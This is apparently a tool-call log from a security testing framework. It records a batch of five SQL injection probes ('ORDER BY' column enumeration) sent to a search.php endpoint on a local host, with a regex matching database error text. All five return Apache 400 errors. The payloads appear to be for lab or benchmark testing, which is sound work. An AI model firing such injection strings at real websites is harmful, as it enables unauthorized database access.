# Tool Call Report: batch_do_http_request

## Basic Info

- **Tool**: batch_do_http_request
- **Task**: 1-3-4
- **Call ID**: 3EOq8G7zLl0q3rc96bWqDv7jQmE

## Parameters

### Raw AI Response

(not available - preset params mode)

### Parsed Parameters (YAML)

``````````yaml
base-url: http://127.0.0.1:8080
concurrent: 5
delay-seconds: 0
https: auto
keyword: error
max-body-size: 4096
method: GET
paths: |-
    /search.php?q=test' ORDER BY 1-- -
    /search.php?q=test' ORDER BY 2-- -
    /search.php?q=test' ORDER BY 3-- -
    /search.php?q=test' ORDER BY 4-- -
    /search.php?q=test' ORDER BY 5-- -
redirect-times: 3
regexp-match: (?i)(error|warning|mysql|syntax|union|select)
timeout: 10
``````````

## Execution Result

(empty)

## STDOUT

``````````
[info] === Batch HTTP Request Tool ===
[info] Total paths to test: 5
[info] Concurrency: 5, Delay: 0.00s, Timeout: 10s
[info] Starting concurrent batch requests...
[info] [3/5] /search.php?q=test' ORDER BY 3-- - -> Status: 400, Size: 302 bytes
[info] [5/5] /search.php?q=test' ORDER BY 5-- - -> Status: 400, Size: 302 bytes
[info] [4/5] /search.php?q=test' ORDER BY 4-- - -> Status: 400, Size: 302 bytes
[info] [1/5] /search.php?q=test' ORDER BY 1-- - -> Status: 400, Size: 302 bytes
[info] [2/5] /search.php?q=test' ORDER BY 2-- - -> Status: 400, Size: 302 bytes
[info] === Batch Request Summary ===
[info] Total: 5, Success: 5, Filtered: 0, Errors: 0
[info] Results saved to: /home/djx/yakit-projects/temp/batch-http-results-1780131142.txt
[info] === Batch HTTP Request Results ===
Total Requests: 5
Successful: 5
Filtered: 0
Errors: 0

--- Request #3 ---
Path: /search.php?q=test' ORDER BY 3-- -
Status: 400
Size: 302 bytes
HTTPS: false
Response:
HTTP/1.1 400 Bad Request
Date: Fri, 29 May 2026 13:03:22 GMT
Server: Apache/2.4.54 (Debian)
Connection: close
Content-Type: text/html; charset=iso-8859-1
Content-Length: 302

<!DOCTYPE HTML PUBLIC "-//IETF//DTD HTML 2.0//EN">
<html><head>
<title>400 Bad Request</title>
</head><body>
<h1>Bad Request</h1>
<p>Your browser sent a request that this server could not understand.<br />
</p>
<hr>
<address>Apache/2.4.54 (Debian) Server at 172.18.0.3 Port 80</address>
</body></html>


--- Request #5 ---
Path: /search.php?q=test' ORDER BY 5-- -
Status: 400
Size: 302 bytes
HTTPS: false
Response:
HTTP/1.1 400 Bad Request
Date: Fri, 29 May 2026 13:03:22 GMT
Server: Apache/2.4.54 (Debian)
Connection: close
Content-Type: text/html; charset=iso-8859-1
Content-Length: 302

<!DOCTYPE HTML PUBLIC "-//IETF//DTD HTML 2.0//EN">
<html><head>
<title>400 Bad Request</title>
</head><body>
<h1>Bad Request</h1>
<p>Your browser sent a request that this server could not understand.<br />
</p>
<hr>
<address>Apache/2.4.54 (Debian) Server at 172.18.0.3 Port 80</address>
</body></html>


--- Request #4 ---
Path: /search.php?q=test' ORDER BY 4-- -
Status: 400
Size: 302 bytes
HTTPS: false
Response:
HTTP/1.1 400 Bad Request
Date: Fri, 29 May 2026 13:03:22 GMT
Server: Apache/2.4.54 (Debian)
Connection: close
Content-Type: text/html; charset=iso-8859-1
Content-Length: 302

<!DOCTYPE HTML PUBLIC "-//IETF//DTD HTML 2.0//EN">
<html><head>
<title>400 Bad Request</title>
</head><body>
<h1>Bad Request</h1>
<p>Your browser sent a request that this server could not understand.<br />
</p>
<hr>
<address>Apache/2.4.54 (Debian) Server at 172.18.0.3 Port 80</address>
</body></html>


--- Request #1 ---
Path: /search.php?q=test' ORDER BY 1-- -
Status: 400
Size: 302 bytes
HTTPS: false
Response:
HTTP/1.1 400 Bad Request
Date: Fri, 29 May 2026 13:03:22 GMT
Server: Apache/2.4.54 (Debian)
Connection: close
Content-Type: text/html; charset=iso-8859-1
Content-Length: 302

<!DOCTYPE HTML PUBLIC "-//IETF//DTD HTML 2.0//EN">
<html><head>
<title>400 Bad Request</title>
</head><body>
<h1>Bad Request</h1>
<p>Your browser sent a request that this server could not understand.<br />
</p>
<hr>
<address>Apache/2.4.54 (Debian) Server at 172.18.0.3 Port 80</address>
</body></html>


--- Request #2 ---
Path: /search.php?q=test' ORDER BY 2-- -
Status: 400
Size: 302 bytes
HTTPS: false
Response:
HTTP/1.1 400 Bad Request
Date: Fri, 29 May 2026 13:03:22 GMT
Server: Apache/2.4.54 (Debian)
Connection: close
Content-Type: text/html; charset=iso-8859-1
Content-Length: 302

<!DOCTYPE HTML PUBLIC "-//IETF//DTD HTML 2.0//EN">
<html><head>
<title>400 Bad Request</title>
</head><body>
<h1>Bad Request</h1>
<p>Your browser sent a request that this server could not understand.<br />
</p>
<hr>
<address>Apache/2.4.54 (Debian) Server at 172.18.0.3 Port 80</address>
</body></html>



[info] 
=== Results Summary Table ===
[info] Index  Path                                               Status   Size      
[info] ----------------------------------------------------------------------
[info] 3      /search.php?q=test' ORDER BY 3-- -                 400      302       
[info] 5      /search.php?q=test' ORDER BY 5-- -                 400      302       
[info] 4      /search.php?q=test' ORDER BY 4-- -                 400      302       
[info] 1      /search.php?q=test' ORDER BY 1-- -                 400      302       
[info] 2      /search.php?q=test' ORDER BY 2-- -                 400      302       
[info] 
=== Batch HTTP Request Complete ===
``````````

## STDERR

(empty)
